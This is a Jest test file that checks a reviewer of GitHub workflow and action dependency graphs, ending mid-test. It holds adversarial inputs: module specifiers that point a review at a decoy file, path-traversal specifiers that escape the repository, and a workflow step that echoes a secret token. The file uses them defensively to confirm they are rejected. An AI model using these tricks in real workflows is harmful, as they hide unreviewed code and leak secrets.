import { createHash } from 'node:crypto';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { execFile, execFileSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import { runInNewContext } from 'node:vm';
import { JSON_SCHEMA, load as loadYaml } from 'js-yaml';
import type { SetupPublisherInventoryDocument, SetupPublisherInventoryUnitKind } from '../../domain/setup_publisher_inventory_review';
import { SETUP_PUBLISHER_HUMAN_REVIEW_POLICY_PATH, SETUP_PUBLISHER_INVENTORY_PATH,
  SETUP_PUBLISHER_INVENTORY_LIMITS } from '../../domain/setup_publisher_inventory_review';
import type { SetupPublisherProposal } from '../../domain/setup_publisher_installation';
import { canonicalPublisherInventoryJson, publisherInventoryContractSha256, publisherInventoryEdgeIdentity,
  publisherInventorySha256, publisherInventoryWorkflowSetSha256 } from '../../application/policies/setup_publisher_inventory_review_policy';
import { setupPublisherFixture } from '../../application/policies/__tests__/fixtures/setup_publisher_fixture';
import { SetupPublisherInventoryReviewAdapter } from '../setup_publisher_inventory_review_adapter';
import { SetupBatchGithubTransport } from '../setup_batch_github_read_adapter';
import type { GithubSetupBatchClient } from '../github/ports/github_setup_batch_protocol';
import { setupInstallationTreeFixture } from './fixtures/setup_installation_tree_fixture';
import { setupPublisherGithubSourceFixture } from './fixtures/setup_publisher_github_source_fixture';
import { SetupPublisherGithubReadAdapter } from '../setup_publisher_github_read_adapter';
import { planSetupPublisherInstallation } from '../../application/policies/setup_publisher_plan_policy';
import { ReviewSetupPublisherUseCase } from '../../application/usecases/setup/review_setup_publisher_use_case';
import { ApplySetupPublisherUseCase, SetupPublisherApplyError } from '../../application/usecases/setup/apply_setup_publisher_use_case';
import { DeliverSetupInstallationUseCase } from '../../application/usecases/setup/deliver_setup_installation_use_case';
import { SetupInstallationGithubDeliveryAdapter } from '../setup_installation_github_delivery_adapter';
import { SetupPublisherJournalAdapter } from '../setup_publisher_journal_adapter';
import { setupBatchMarker } from '../../application/policies/setup_batch_policy';
import type { SetupPublisherJournalPort } from '../../application/ports/setup_publisher_apply_ports';
import { InstallSetupPublisherUseCase } from '../../application/usecases/setup/install_setup_publisher_use_case';
import { SETUP_PUBLISHER_WORKFLOW_PATH } from '../../domain/setup_publisher_installation';
import type { SetupPublisherOperation } from '../../domain/setup_publisher_installation';

type Mutable<T> = T extends readonly (infer U)[] ? Mutable<U>[] : T extends object ? { -readonly [K in keyof T]: Mutable<T[K]> } : T;
const hash = (value: string) => createHash('sha256').update(value).digest('hex');
const blob = (value: string) => createHash('sha1').update(`blob ${Buffer.byteLength(value)}\0${value}`).digest('hex');
const head = '6'.repeat(40), evidenceBase = '7'.repeat(40), workflowPath = '.github/workflows/ci.yml';
const marker = (document: SetupPublisherInventoryDocument) => '<!-- copilot:publisher-inventory-review:v2 -->\n'
  + JSON.stringify({ kind: 'bugbot-publisher-inventory-review', decision: 'compatible', documentSha256: publisherInventorySha256(document),
    destinationRepositoryId: document.destination.repositoryId, destinationHead: document.destination.head,
    publisherContractSha256: document.publisher.contractSha256, reviewerActorId: 17,
    reviewerAttestation: 'independent-human-personal-review' }) + '\n<!-- /copilot:publisher-inventory-review:v2 -->';

/** Most authored controls exercise POSIX commands, so declare that fixture intent explicitly. */
function fixturePosixShells(source: string): string {
  try {
    const root = loadYaml(source, { schema: JSON_SCHEMA }) as Record<string, unknown>;
    if (!root || typeof root !== 'object') return source;
    let changed = false;
    const steps = (items: unknown): void => {
      if (!Array.isArray(items)) return;
      for (const step of items) if (step && typeof step === 'object' && typeof step.run === 'string' && step.shell === undefined) {
        step.shell = 'bash'; changed = true;
      }
    };
    if (root.jobs && typeof root.jobs === 'object') for (const job of Object.values(root.jobs)) {
      if (job && typeof job === 'object') steps((job as Record<string, unknown>).steps);
    }
    if (root.runs && typeof root.runs === 'object') steps((root.runs as Record<string, unknown>).steps);
    return changed ? JSON.stringify(root) + '\n' : source;
  } catch { return source; } // Malformed/recursive metadata must still reach the real rejecting parser.
}

/** Real Git-object fixtures through the actual transport/reader; no ready verdict is injected. */
function fixture(options: { workflow?: string; workflowPath?: string; programs?: { id: string; path: string; kind: SetupPublisherInventoryUnitKind; content: string }[];
  edges?: { from: string; to: string; role: string }[]; bindPosixShells?: boolean;
  humanPolicy?: string | null; humanPolicyMode?: '100644' | '100755'; sourceBundle?: string } = {}) {
  const baseline = setupPublisherFixture(), { target, source } = baseline.inspection;
  const sdk = setupPublisherGithubSourceFixture(options.sourceBundle);
  source.actionManifestSha256 = baseline.proposal.source.actionManifestSha256 = hash(sdk.files['action.yml']);
  source.actionBundleSha256 = baseline.proposal.source.actionBundleSha256 = hash(sdk.files['build/github_action/index.js']);
  const rawWorkflow = options.workflow ?? 'name: CI\non: push\njobs:\n  inspect:\n    steps:\n      - run: printf ok\n';
  const bindShell = options.bindPosixShells === false ? (value: string) => value : fixturePosixShells;
  const workflow = bindShell(rawWorkflow), programs = options.programs?.map(program => ({ ...program,
    content: ['workflow', 'reusable-workflow', 'action', 'composite-action'].includes(program.kind)
      || program.kind === 'shell-program' && /\.ya?ml$/u.test(program.path) ? bindShell(program.content) : program.content }));
  const entryPath = options.workflowPath ?? workflowPath;
  const files = new Map([[entryPath, workflow],
    ...[baseline.inspection.installation.manifest!, ...baseline.inspection.installation.guidance].map(f => [f.path, f.content] as [string, string]),
    ...(programs ?? []).map(p => [p.path, p.content] as [string, string])]);
  if (options.humanPolicy !== null) files.set(SETUP_PUBLISHER_HUMAN_REVIEW_POLICY_PATH,
    options.humanPolicy ?? canonicalPublisherInventoryJson({ schemaVersion: 1,
      kind: 'bugbot-publisher-human-reviewer-policy', humanReviewerActorIds: [17, 18] }));
  const modes = new Map<string, '100644' | '100755'>([[SETUP_PUBLISHER_HUMAN_REVIEW_POLICY_PATH, options.humanPolicyMode ?? '100644']]);
  const sourceTree = setupInstallationTreeFixture(files, modes);
  const trees = new Map<string, unknown>(), blobs = new Map<string, unknown>(), commits = new Map<string, string>();
  const retain = (contents: Map<string, string>) => {
    const git = setupInstallationTreeFixture(contents, modes);
    for (const content of contents.values()) blobs.set(blob(content), { sha: blob(content), size: Buffer.byteLength(content),
      encoding: 'base64', content: Buffer.from(content).toString('base64') });
    for (const [sha, value] of git.trees) trees.set(sha, { ...value, tree: value.tree.map(entry => ({ ...entry,
      ...(entry.type === 'blob' ? { size: (blobs.get(entry.sha) as { size: number }).size } : {}) })) });
    return git.root;
  };
  commits.set(target.baseSha, retain(files));
  const file = { path: entryPath, mode: '100644' as const, blob: blob(workflow), contentSha256: hash(workflow) };
  const publisher = { repositoryId: source.repositoryId, commit: source.commit, workflowSha256: hash(source.workflow),
    actionManifestSha256: source.actionManifestSha256, actionBundleSha256: source.actionBundleSha256 };
  const unit = (id: string, path: string, kind: SetupPublisherInventoryUnitKind, content: string) => ({ id, path, kind,
    mode: '100644' as const, blob: blob(content), contentSha256: hash(content), repositoryId: target.id,
    repository: `${target.owner}/${target.name}`, commit: target.baseSha, tree: sourceTree.root,
    behavior: 'Independent fixture review claim about these exact committed bytes.' });
  const document: Mutable<SetupPublisherInventoryDocument> = { schemaVersion: 1, kind: 'bugbot-publisher-producer-inventory-review',
    destination: { repositoryId: target.id, repository: `${target.owner}/${target.name}`, defaultBranch: target.defaultBranch,
      head: target.baseSha, tree: sourceTree.root }, publisher: { ...publisher, contractSha256: publisherInventoryContractSha256(publisher) },
    workflowSetSha256: publisherInventoryWorkflowSetSha256([file]),
    workflows: [{ ...file, entryUnits: ['workflow-ci'], disposition: 'non-producer' }],
    units: [unit('workflow-ci', entryPath, 'workflow', workflow),
      ...(programs ? programs.map(p => unit(p.id, p.path, p.kind, p.content))
        : [unit('shell-ci', entryPath, 'shell-program', workflow)])].sort((a, b) => a.id.localeCompare(b.id)),
    edges: options.edges ?? [{ from: 'workflow-ci', to: 'shell-ci', role: 'run:inspect:1' }], inputs: [] };
  const evidenceFiles = new Map<string, string>([['README.md', 'Evidence base, independently authenticated.\n']]);
  commits.set(evidenceBase, retain(evidenceFiles));
  const locator = { pullRequest: 81, head, documentSha256: '' };
  const pull: Record<string, unknown> = { number: 81, state: 'open', merged: false, user: { id: 9, login: 'preparer', type: 'User' },
    commits: 1,
    head: { sha: head, ref: 'feature/inventory-review', repo: { id: target.id, full_name: 'owner/project' } },
    base: { sha: evidenceBase, repo: { id: target.id, full_name: 'owner/project' } } };
  let reviews: unknown[] = [], permission: unknown = { permission: 'write', user: { id: 17, login: 'reviewer' } };
  let preparingCommits: unknown[] = [{ sha: head, author: { id: 9, login: 'preparer', type: 'User' },
    committer: { id: 9, login: 'preparer', type: 'User' } }];
  let activity: unknown[] = [{ id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head,
    activity_type: 'push', actor: { id: 9, login: 'preparer', type: 'User' } },
  { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
    activity_type: 'branch_creation', actor: { id: 9, login: 'preparer', type: 'User' } }];
  const seal = () => {
    document.units.sort((a, b) => a.id < b.id ? -1 : a.id > b.id ? 1 : 0);
    document.edges.sort((a, b) => publisherInventoryEdgeIdentity(a) < publisherInventoryEdgeIdentity(b) ? -1 : 1);
    document.inputs.sort((a, b) => a.id < b.id ? -1 : 1);
    locator.documentSha256 = publisherInventorySha256(document);
    commits.set(head, retain(new Map([...evidenceFiles, [SETUP_PUBLISHER_INVENTORY_PATH, canonicalPublisherInventoryJson(document)]])));
    reviews = [{ id: 101, user: { id: 17, login: 'reviewer', type: 'User' }, state: 'APPROVED',
      submitted_at: '2026-11-28T00:00:00Z', commit_id: head, body: marker(document) }];
  };
  seal();
  const request = jest.fn<ReturnType<GithubSetupBatchClient['request']>, Parameters<GithubSetupBatchClient['request']>>(async (route, p) => {
    if (route === 'GET /user') return { data: { id: 7 }, headers: { 'x-oauth-scopes': 'repo, workflow' } };
    if (p.owner === 'vypdev' && p.repo === 'copilot') return sdk.request(route, p);
    if (!route.startsWith('GET ') || p.owner !== target.owner || p.repo !== target.name) throw new Error('outside fixture read scope');
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: target.id, name: target.name, full_name: 'owner/project',
      owner: { id: target.ownerId, login: target.owner, type: 'Organization' }, default_branch: target.defaultBranch,
      private: target.private, archived: false, disabled: false, permissions: { push: true } } };
    if (route.endsWith('/git/ref/{ref}')) return { data: { ref: 'refs/heads/main', object: { type: 'commit', sha: target.baseSha } } };
    if (route.endsWith('/pulls/{pull_number}')) return { data: pull };
    if (route.endsWith('/reviews')) return { data: reviews.slice((Number(p.page) - 1) * 100, Number(p.page) * 100) };
    if (route.endsWith('/pulls/{pull_number}/commits')) return { data: preparingCommits.slice((Number(p.page) - 1) * 100, Number(p.page) * 100) };
    if (route.endsWith('/activity')) return { data: activity };
    if (route.endsWith('/permission')) return { data: permission };
    if (route.endsWith('/git/commits/{commit_sha}')) return { data: { sha: p.commit_sha, tree: { sha: commits.get(String(p.commit_sha)) } } };
    if (route.endsWith('/git/trees/{tree_sha}')) return { data: trees.get(String(p.tree_sha)) };
    if (route.endsWith('/git/blobs/{file_sha}')) return { data: blobs.get(String(p.file_sha)) };
    throw new Error('unexpected authenticated fixture read');
  });
  const transport = new SetupBatchGithubTransport({ getClient: () => ({ request }) });
  const adapter = new SetupPublisherInventoryReviewAdapter(transport), reader = new SetupPublisherGithubReadAdapter(transport, sdk.credentials);
  const proposal: SetupPublisherProposal = { ...baseline.proposal, schemaVersion: 2, inventoryReview: locator };
  const observed = { target, source, tree: sourceTree.root, workflows: [{ path: entryPath, mode: '100644', content: workflow }] };
  return { document, proposal, observed, pull, request, trees, blobs, commits, locator, seal, files, retain, transport,
    addReviewFile: (path: string, content: string) => { evidenceFiles.set(path, content); seal(); },
    setReviews: (value: unknown[]) => { reviews = value; }, setPermission: (value: unknown) => { permission = value; },
    setPreparingCommits: (value: unknown[]) => { preparingCommits = value; },
    setActivity: (value: unknown[]) => { activity = value; },
    credentials: sdk.credentials, sourceFiles: sdk.files,
    inspect: () => adapter.inspect(proposal, observed, 'private-inventory-fixture'),
    inspectComplete: (input: SetupPublisherProposal = proposal) => reader.inspect(input) };
}

function variableFixture(options: { organization?: unknown[]; repository?: unknown[];
  expected?: Record<string, { origin: 'repository-variable' | 'organization-variable'; value: string }>;
  ownerType?: string; public?: boolean;
  response?: (route: string, parameters: Record<string, unknown>, data: unknown) => unknown } = {}) {
  const definition = '${{ toJSON(vars) }}', env = { INPUT_VARS_JSON: definition };
  const f = fixture({ workflow: `on: push\nenv: ${JSON.stringify(env)}\njobs:\n  inspect:\n    steps: []\n` });
  if (options.public) f.observed.target.private = false;
  const source = f.document.units.find(u => u.id === 'workflow-ci')!;
  const anchor = { workflow: workflowPath, job: '', step: 0, input: 'env:INPUT_VARS_JSON', origin: 'input-vars-json' as const };
  f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
    kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
      path: source.path, contentSha256: source.contentSha256 }, definition, effectiveEnvironment: env, callerInputs: {},
    variables: { effectiveVariablesSha256: publisherInventorySha256(options.expected ?? {}) } }) });
  bindVariableContext(f, options.expected ?? {});
  const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    let data: unknown;
    const page = (values: unknown[], key: string) => ({ total_count: values.length,
      [key]: values.slice((Number(parameters.page) - 1) * 30, Number(parameters.page) * 30) });
    if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables') data = page(options.organization ?? [], 'variables');
    else if (route === 'GET /repos/{owner}/{repo}/actions/variables') data = page(options.repository ?? [], 'variables');
    else {
      const response = await original(route, parameters); data = response.data;
      if (route === 'GET /repos/{owner}/{repo}' && parameters.repo === 'project' && options.ownerType) {
        const repository = data as { owner: object }; data = { ...repository, owner: { ...repository.owner, type: options.ownerType } };
      }
      return { ...response, data: options.response ? options.response(route, parameters, data) : data };
    }
    return { data: options.response ? options.response(route, parameters, data) : data };
  });
  return f;
}

function bindVariableContext(f: ReturnType<typeof fixture>, expected: Record<string, { origin: 'repository-variable' | 'organization-variable'; value: string }>) {
  for (const workflow of f.document.workflows) {
    const source = f.document.units.find(unit => unit.id === workflow.entryUnits[0])!;
    const anchor = { workflow: workflow.path, job: '', step: 0, input: 'vars-context', origin: 'literal' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-variable-context', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 },
      variables: { effectiveVariablesSha256: publisherInventorySha256(expected) } }) });
  }
  f.seal();
}

function conditionalFixture(location: 'job' | 'step' | 'concurrency', bind = false) {
  const condition = "vars.MODE == 'publish'";
  const workflow = location === 'concurrency'
    ? 'on: push\nconcurrency:\n  group: ${{ vars.MODE }}\n  cancel-in-progress: false\njobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n'
    : location === 'job' ? `on: push\njobs:\n  inspect:\n    if: ${condition}\n    steps:\n      - run: printf reviewed\n`
    : `on: push\njobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n        if: ${condition}\n`;
  const f = fixture({ workflow }), original = f.request.getMockImplementation()!;
  let mode: string | undefined = 'observe';
  f.request.mockImplementation(async (route, parameters) => {
    if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables') return { data: { total_count: 0, variables: [] } };
    if (route === 'GET /repos/{owner}/{repo}/actions/variables') return { data: { total_count: mode === undefined ? 0 : 1, variables: mode === undefined ? [] : [{ name: 'MODE', value: mode }] } };
    return original(route, parameters);
  });
  if (bind) bindVariableContext(f, { MODE: { origin: 'repository-variable', value: mode! } });
  return { ...f, setMode: (value: string | undefined) => { mode = value; } };
}

function controlledDelivery(f: ReturnType<typeof fixture>, created: (effect: 'tree' | 'commit' | 'branch' | 'pull-request') => void) {
  const original = f.request.getMockImplementation()!, operation = '11111111-1111-4111-8111-111111111111';
  const commit = 'c'.repeat(40), branchName = `setup/copilot/${operation}`, prepared = new Map(f.files);
  let tree = '', branch: string | undefined, pulls: unknown[] = [];
  f.request.mockImplementation(async (route, p) => {
    if (p.owner !== 'owner' || p.repo !== 'project') return original(route, p);
    if (route === 'POST /repos/{owner}/{repo}/git/trees') {
      expect(p.base_tree).toBe(f.observed.tree);
      for (const file of p.tree as { path: string; content: string }[]) prepared.set(file.path, file.content);
      tree = f.retain(prepared); created('tree'); return { data: { sha: tree } };
    }
    if (route === 'POST /repos/{owner}/{repo}/git/commits') {
      expect(p.parents).toEqual([f.proposal.destination.head]); expect(p.tree).toBe(tree);
      created('commit'); return { data: { sha: commit } };
    }
    if (route.endsWith('/git/commits/{commit_sha}') && p.commit_sha === commit) return { data: { sha: commit,
      parents: [{ sha: f.proposal.destination.head }], tree: { sha: tree } } };
    if (route.endsWith('/contents/{path}')) return { data: { encoding: 'base64',
      content: Buffer.from(prepared.get('.copilot/setup-manifest.json')!).toString('base64') } };
    if (route.endsWith('/git/ref/{ref}') && p.ref === `heads/${branchName}`) {
      if (!branch) throw { status: 404 }; return { data: { object: { sha: branch } } };
    }
    if (route === 'POST /repos/{owner}/{repo}/git/refs') {
      expect(p.ref).toBe(`refs/heads/${branchName}`); expect(p.sha).toBe(commit); branch = commit;
      created('branch'); return { data: {} };
    }
    if (route === 'GET /repos/{owner}/{repo}/pulls') return { data: pulls };
    if (route === 'POST /repos/{owner}/{repo}/pulls') {
      expect(p.head).toBe(branchName); expect(p.base).toBe('main');
      pulls = [{ number: 73, state: 'open', body: p.body, head: { ref: branchName, sha: commit, repo: { id: 42 } },
        base: { ref: 'main', repo: { id: 42 } } }];
      created('pull-request'); return { data: pulls[0] };
    }
    return original(route, p);
  });
  return { operation, branchName, commit, get tree() { return tree; }, get pulls() { return pulls; } };
}

function executeControlledInstallation(f: ReturnType<typeof fixture>, journal: SetupPublisherJournalPort, resume = false) {
  const review = new ReviewSetupPublisherUseCase({ inspect: proposal => f.inspectComplete(proposal), present: async () => undefined,
    confirm: async () => 'approve', active: () => true });
  const apply = new ApplySetupPublisherUseCase({ coordinator: new DeliverSetupInstallationUseCase(), journal, active: () => true,
    delivery: (plan, session, fresh) => f.credentials.bind(session, token => new SetupInstallationGithubDeliveryAdapter(f.transport,
      { target: plan.target, operationId: plan.operationId, digest: plan.digest, files: plan.files,
        title: 'Reviewed installation fixture', body: setupBatchMarker(plan.operationId, plan.target.id) }, token, fresh)) });
  return new InstallSetupPublisherUseCase(review, apply, journal).execute({ proposal: f.proposal,
    operationId: '11111111-1111-4111-8111-111111111111', dryRun: false, resume });
}

function reviewedOperation(f: ReturnType<typeof fixture> = fixture()) {
  const present = jest.fn(async () => undefined), confirm = jest.fn(async (): Promise<'approve'> => 'approve');
  const active = jest.fn(() => true), apply = jest.fn(async () => 'controlled-result');
  const review = new ReviewSetupPublisherUseCase({ inspect: proposal => f.inspectComplete(proposal), present, confirm, active });
  return { ...f, present, confirm, active, apply,
    execute: () => review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: false }, apply) };
}

function nodeAction(main: string, helper?: string, concurrency = '') {
  return fixture({ workflow: `on: push\n${concurrency}jobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: 'name: Fixture\nruns:\n  using: node24\n  main: main.js\n' },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: main },
      ...(helper === undefined ? [] : [{ id: 'helper', path: 'action/helper.js', kind: 'node-entrypoint' as const, content: helper }])],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
      ...(helper === undefined ? [] : [{ from: 'main', to: 'helper', role: 'import:1' }])] });
}

function trustedPublisherWriter(concurrency: string, jobs: readonly boolean[] = [false]) {
  const bundle = 'client.issues.updateComment({body: "<!-- copilot:bugbot-status -->"});\n';
  const commit = setupPublisherFixture().proposal.source.commit;
  const names = jobs.map((_, index) => index === 0 ? 'inspect' : `sibling-${index}`);
  const jobPolicy = { group: 'copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}',
    queue: 'max', 'cancel-in-progress': false };
  const workflow = `on: push\n${concurrency}jobs:\n` + names.map((name, index) => `  ${name}:\n`
    + (jobs[index] ? `    concurrency: ${JSON.stringify(jobPolicy)}\n` : '')
    + `    steps:\n      - uses: vypdev/copilot@${commit}\n`).join('');
  const f = fixture({ workflow, sourceBundle: bundle, programs: [],
    edges: [...names.map(name => ({ from: 'workflow-ci', to: 'publisher-action', role: `uses:${name}:1` })),
      { from: 'publisher-action', to: 'publisher-main', role: 'main' }] });
  for (const [id, path, kind] of [['publisher-action', 'action.yml', 'action'],
    ['publisher-main', 'build/github_action/index.js', 'node-entrypoint']] as const) {
    const content = f.sourceFiles[path];
    f.document.units.push({ id, path, kind, repositoryId: f.document.publisher.repositoryId, repository: 'vypdev/copilot',
      commit, tree: '5'.repeat(40), mode: '100644', blob: blob(content), contentSha256: hash(content),
      behavior: 'Exact reviewed publisher source fixture.' });
  }
  f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  return f;
}

function nodeModuleFixture(specifier: string, helperPath: string, form: 'import' | 'dynamic' | 'export' | 'require' = 'import',
  mainPath = 'action/main.mjs', unboundActualPath?: string) {
  const main = form === 'require' ? `require(${JSON.stringify(specifier)});\n` : form === 'dynamic'
    ? `await import(${JSON.stringify(specifier)});\n` : `${form === 'export' ? 'export * from' : 'import'} ${JSON.stringify(specifier)};\n`;
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: `runs:\n  using: node24\n  main: ${JSON.stringify(mainPath.slice(7))}\n` },
      { id: 'main', path: mainPath, kind: 'node-entrypoint', content: main },
      { id: 'helper', path: helperPath, kind: 'node-entrypoint', content: 'console.log("BOUND_HELPER");\n' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
      { from: 'main', to: 'helper', role: 'import:1' }] });
  if (unboundActualPath) {
    f.files.set(unboundActualPath, 'console.log("UNBOUND_REAL");\n');
    const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
    f.observed.tree = f.document.destination.tree = tree;
    for (const unit of f.document.units) unit.tree = tree;
    f.seal();
  }
  return f;
}
it.each([
  { specifier: './helper.mjs?reviewed', form: 'import' },
  { specifier: './helper.mjs#reviewed', form: 'import' },
  { specifier: './helper%2Emjs', form: 'import' },
  { specifier: './helper.mjs?reviewed', form: 'dynamic' },
  { specifier: './helper.mjs?reviewed', form: 'export' },
] as const)('publisher-inventory-C27: ESM $form cannot review a decoy instead of the actual URL target: $specifier', async row => {
  const f = nodeModuleFixture(row.specifier, 'action/' + row.specifier.slice(2), row.form, undefined, 'action/helper.mjs');
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each([
  { specifier: './helper.mjs?reviewed', helper: 'action/helper.mjs', form: 'import' },
  { specifier: './helper.mjs#reviewed', helper: 'action/helper.mjs', form: 'import' },
  { specifier: './helper%2Emjs', helper: 'action/helper.mjs', form: 'import' },
  { specifier: './helper.mjs?reviewed', helper: 'action/helper.mjs', form: 'dynamic' },
  { specifier: './helper.mjs#reviewed', helper: 'action/helper.mjs', form: 'export' },
  { specifier: './helper%23literal.mjs', helper: 'action/helper#literal.mjs', form: 'import' },
  { specifier: './helper.mjs?runtime', helper: 'action/dir?literal/helper.mjs', main: 'action/dir?literal/main.mjs', form: 'import' },
] as const)('publisher-inventory-C27: ESM $form binds its canonical Git file without excluding valid URL metadata: $specifier', async row => {
  const f = nodeModuleFixture(row.specifier, row.helper, row.form, 'main' in row ? row.main : undefined);
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
// Separate inventory inspection from child execution so a coverage timeout identifies its phase.
const commonJsLiteralSpecifiers = ['./helper.cjs#reviewed', './helper%2Ecjs'] as const;
const commonJsChildTimeoutMs = 30_000;
const execFileAsync = promisify(execFile);
async function executeCommonJsChild(directory: string): Promise<string> {
  try {
    const { stdout } = await execFileAsync(process.execPath, [join(directory, 'main.cjs')], {
      cwd: directory, env: {}, encoding: 'utf8', timeout: commonJsChildTimeoutMs, maxBuffer: 8 * 1024,
    });
    return stdout;
  } catch (error) {
    if (error instanceof Error && 'killed' in error && error.killed === true) {
      error.message = `publisher-inventory-C27 child execution exceeded its 30-second bound: ${error.message}`;
    }
    throw error;
  }
}
it.each(commonJsLiteralSpecifiers)(
  'publisher-inventory-C27: CommonJS inventory retains a literal filesystem specifier: %s', async specifier => {
    const f = nodeModuleFixture(specifier, 'action/' + specifier.slice(2), 'require', 'action/main.cjs');
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  });
it.each(commonJsLiteralSpecifiers)(
  'publisher-inventory-C27: CommonJS child executes the literal filesystem specifier: %s', async specifier => {
    const f = nodeModuleFixture(specifier, 'action/' + specifier.slice(2), 'require', 'action/main.cjs');
    const directory = await mkdtemp(join(tmpdir(), 'copilot-commonjs-literal-'));
    try {
      await writeFile(join(directory, 'main.cjs'), f.files.get('action/main.cjs')!);
      await writeFile(join(directory, specifier.slice(2)), f.files.get('action/' + specifier.slice(2))!);
      expect(await executeCommonJsChild(directory)).toBe('BOUND_HELPER\n');
    } finally { await rm(directory, { recursive: true, force: true }); }
  }, 35_000);
it('publisher-inventory-C27: a delayed real CommonJS child completes past the former four-second bound', async () => {
  const f = nodeModuleFixture('./helper.cjs#reviewed', 'action/helper.cjs#reviewed', 'require', 'action/main.cjs');
  const directory = await mkdtemp(join(tmpdir(), 'copilot-commonjs-literal-'));
  try {
    await writeFile(join(directory, 'main.cjs'), `setTimeout(() => {\n${f.files.get('action/main.cjs')!}\n}, 4_250);\n`);
    await writeFile(join(directory, 'helper.cjs#reviewed'), f.files.get('action/helper.cjs#reviewed')!);
    expect(await executeCommonJsChild(directory)).toBe('BOUND_HELPER\n');
  } finally { await rm(directory, { recursive: true, force: true }); }
}, 35_000);
it.each(['../../__copilot_inventory_left__/action/helper.mjs', '../../__copilot_inventory_right__/action/helper.mjs',
  './helper%2fmjs', './helper%FF.mjs'])(
  'publisher-inventory-C27: repository escapes and invalid file URLs remain unresolved: %s', async specifier => {
    const helper = specifier.startsWith('./') ? 'action/' + specifier.slice(2) : 'action/helper.mjs';
    const f = nodeModuleFixture(specifier, helper);
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });

function bindRootEnvironment(f: ReturnType<typeof fixture>, values: Record<string, unknown>) {
  const unit = f.document.units.find(u => u.id === 'workflow-ci')!;
  for (const [name, definition] of Object.entries(values)) {
    const anchor = { workflow: workflowPath, job: '', step: 0, input: `env:${name}`,
      origin: typeof definition === 'string' && definition.includes('${{ secrets.') ? 'symbolic-secret' as const : 'workflow-env' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
        path: unit.path, contentSha256: unit.contentSha256 }, definition, effectiveEnvironment: values, callerInputs: {}, variables: {} }) });
  }
  f.seal();
}

/** Complete source graph with a reviewed decoy and an undeclared executable. */
it.each<{ name: string; runner?: string; shell?: string; allowed: boolean; secret?: boolean; original?: boolean }>([
  { name: 'reported Windows implicit PowerShell Secret read', runner: 'windows-latest', secret: true, original: true, allowed: false },
  { name: 'Windows interpreter-dependent escaped literal', runner: 'windows-latest', secret: true, allowed: false },
  { name: 'Windows unspecified interpreter', runner: 'windows-latest', allowed: false },
  { name: 'Linux unspecified interpreter', runner: 'ubuntu-latest', allowed: false },
  { name: 'no runner witness or explicit interpreter', allowed: false },
  { name: 'explicit Bash on Windows', runner: 'windows-latest', shell: 'bash', secret: true, allowed: true },
  { name: 'explicit sh on Linux', runner: 'ubuntu-latest', shell: 'sh', allowed: true },
  { name: 'explicit unsupported PowerShell', runner: 'windows-latest', shell: 'pwsh', allowed: false },
  { name: 'unbound interpreter expression', runner: 'ubuntu-latest', shell: '${{ inputs.shell }}', allowed: false },
  { name: 'unsupported custom interpreter template', runner: 'ubuntu-latest', shell: 'bash {0}', allowed: false },
])('publisher-inventory-C27: review-2eb effective interpreter, $name', async row => {
  const env = row.secret ? { ...(row.original ? { env: '' } : {}), TOKEN: '${{ secrets.TOKEN }}' } : {};
  const workflow = `on: push\nenv: ${JSON.stringify(env)}\njobs:\n  inspect:\n`
    + (row.runner ? `    runs-on: ${row.runner}\n` : '') + '    steps:\n'
    + `      - run: ${JSON.stringify(row.secret ? row.original ? 'echo $env:TOKEN' : 'echo "\\$env:TOKEN"' : 'printf ok')}\n`
    + (row.shell !== undefined ? `        shell: ${JSON.stringify(row.shell)}\n` : '');
  const f = fixture({ workflow, bindPosixShells: false }); bindRootEnvironment(f, env);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
});
it('publisher-inventory-C27: review-2eb a composite run must declare its supported interpreter', async () => {
  const action = 'runs:\n  using: composite\n  steps:\n    - run: printf ok\n';
